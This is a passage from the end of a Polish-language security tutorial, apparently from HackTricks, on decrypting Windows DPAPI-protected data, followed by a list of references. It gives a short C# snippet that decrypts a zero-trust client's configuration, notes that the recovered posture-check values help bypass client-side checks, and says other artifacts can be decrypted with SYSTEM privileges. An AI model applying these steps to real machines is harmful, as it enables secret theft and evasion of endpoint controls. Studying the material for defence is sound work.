byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Odszyfrowanie ujawnia kompletną konfigurację JSON, w tym wszystkie **kontrole stanu urządzenia** i oczekiwane dla nich wartości — informacje bardzo przydatne przy próbach obejścia zabezpieczeń po stronie klienta.

> WSKAZÓWKA: pozostałe zaszyfrowane artefakty (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) są chronione przez DPAPI **bez** entropii (`16` bajtów o wartości zero). Można je zatem odszyfrować bezpośrednio za pomocą `ProtectedData.Unprotect` po uzyskaniu uprawnień SYSTEM.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Synacktiv – Czy można ufać zerowemu zaufaniu? Omijanie kontroli stanu urządzenia Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Sekrety DPAPI. Analiza bezpieczeństwa i odzyskiwanie danych w DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Odczytywanie zaszyfrowanych sekretów DPAPI za pomocą Mimikatz i C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 — podatność na podszywanie się w Windows DPAPI (Data Protection Application Programming Interface)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Zwiększanie bezpieczeństwa plików cookie Chrome w systemie Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: proste wyodrębnianie opcjonalnej entropii DPAPI](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Informacje o wydaniu hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop — repozytorium GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 — strona projektu w PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket — dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: nadużywanie uprawnień ACL w AD, łamanie Argon2 KeePassXC i odszyfrowywanie DPAPI w celu uzyskania uprawnień administratora kontrolera domeny](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome — użycie i opcje](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI w akcji: wykorzystanie AI w rzeczywistych atakach na organizacje](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn — przechowywanie zaszyfrowanych danych serwera raportów](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn — plik konfiguracyjny RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
